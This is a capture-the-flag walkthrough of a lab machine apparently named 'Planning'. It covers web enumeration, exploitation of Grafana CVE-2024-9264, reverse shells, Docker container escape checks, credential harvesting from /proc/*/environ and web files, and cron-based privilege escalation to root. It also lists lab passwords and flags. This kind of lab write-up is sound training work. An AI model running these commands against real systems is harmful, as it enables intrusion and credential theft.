# Enumeration

| Property              | Value        |
| --------------------- | ------------ |
| IP                    | 10.10.11.68  |
| OS family             | Linux        |
| Ports                 | 22,80        |
| Domain                |              |
| Hostname              |              |
| Web server            | nginx/1.24.0 |
| Web server language   | PHP          |
| Web server frameworks |              |

## Foothold
Initial enumeration
- Interesting ports:
- Initial creds: admin:`0D5oT70Fq13EvB5r`

HTTP
- libs: easing, waypoints, counterup, owl.carousel
- Contact form doesn't do anything
- Can enroll in a course at http://planning.htb/enroll.php
- Can also search at http://planning.htb/index.php
- `gobuster vhost` finds grafana.planning.htb
- grafana.planning.htb
	- Grafana 11.0.0 -> Googling finds CVE-2024-9264 -> required duckdb to be installed
	- Can install plugins if needed
	- Can exploit the CVE to get `root` inside the Grafana Docker container


Commands
```bash
nmap -T4 -sS $ip
nmap -T4 -sS -p- -sC -sV -oN nmap.txt $ip
getports nmap.txt

# HTTP
gobuster vhost -u http://planning.htb -w $SUBDOMS100k --append-domain planning.htb
feroxbuster -u http://planning.htb -w $DIRBBIG -x php,txt

# CVE-2024-9264 exploitation
bin/python3 CVE-2024-9264.py -u admin -p '0D5oT70Fq13EvB5r' -c whoami http://grafana.planning.htb  # Returns "root"
bin/python3 CVE-2024-9264.py -u admin -p '0D5oT70Fq13EvB5r' -c '/tmp/revy' http://grafana.planning.htb  # Shell as root, but can't find root.txt or any other files for that matter

# Grafana docker container escape
cat /proc/1/mounts  # Look for `device_name / fs_type ...` -> then `mount device_name /mnt/host`
find / -name "*docker*"  # Looks for docker.sock
# Check for kernel exploits, since containers still share the kernel with the host
# Get IP
ip a
cat /etc/hosts  # If `ip` and similar commands are not available

# Linpeas findings
cat /proc/*/environ  # Finds credentials enzo:RioTecRANDEntANT!
ssh enzo@$ip  # Works with password RioTecRANDEntANT!
```
## Privilege escalation

| Property       | Value                    |
| -------------- | ------------------------ |
| Internal ports | 53,40283,33060,3000,8000 |
| Processes      |                          |
| Architecture   |                          |
| Kernel version | 6.8.0-59-generic         |
| OS name        | Ubuntu 22.04.4 LTS       |
| Mounts         |                          |
| Hostname       |                          |
Logged in as `enzo`
- SQL
	- Found creds `root`:`EXTRapHY` and DB name `edukate`
- Port 40283
	- Web server with 404 for all searched pages
- Port 8000
	- Web app that requires creds for auth
	- Creds found in /opt/crontabs/crontab.db work: `root`:`P4ssw0rdS0pRi0T3c`
	- Can create a new cronjob for `/tmp/revy` in the web UI to get a reverse shell as root

Commands
```bash
# Nothing useful for basic commands
sudo -l
whoami
cat /etc/issue; uname -a
ss -ltn
ps auxww
find -perm -u=s 

# Check for info in web files
cd /var/www/web
grep -R -i password -l
grep -i password index.php  # Finds SQL connection creds: root:EXTRapHY @ edukate
mysql -u root -p edukate

# linpeas.sh findings
cat /usr/bin/gettext.sh  # Standard GNU/Posix tool
cd /home/enzo/.gnupg  # Seems complex, probably not useful
ls /opt
cat /opt/crontabs/crontab.db  # Finds password P4ssw0rdS0pRi0T3c
# Create new cronjob in the web UI for 127.0.0.1:40283 to get root
```
# Data
Users

| Username | Password            | Hash | Email | Comments |     |
| -------- | ------------------- | ---- | ----- | -------- | --- |
| admin    | `0D5oT70Fq13EvB5r`  |      |       |          |     |
| info     |                     |      |       |          |     |
| enzo     | `RioTecRANDEntANT!` |      |       |          |     |

Database tables for database `placeholder`

| Table | Columns |
| ----- | ------- |
|       |         |

# Exploitation commands
```bash
```

# Flags

| user.txt | 1c1d14d435d1ce65185b0a6491d35807 |
| -------- | -------------------------------- |
| root.txt | ad40c26ad40ff4b5319ad90bcdce12d4 |
# Lessons learned
Container escapes
- Run Linpeas as soon as you know you're in a container
- `cat /proc/1/mounts` and `mount` the file system for ` / `
- `find / -name "*docker*"` to find Docker socket -> run `docker` commands if found
- Maybe kernel exploit
- Google `nsenter` and `chroot` jailbreaks if necessary

HTTP(s)
- First steps should be `gobuster vhost`, `gobuster dns`, and `feroxbuster` to make sure we don't miss easy attack vectors
- Then version exploit/vulnerability checks
- Then login forms
- Then webapp-specific exploitation
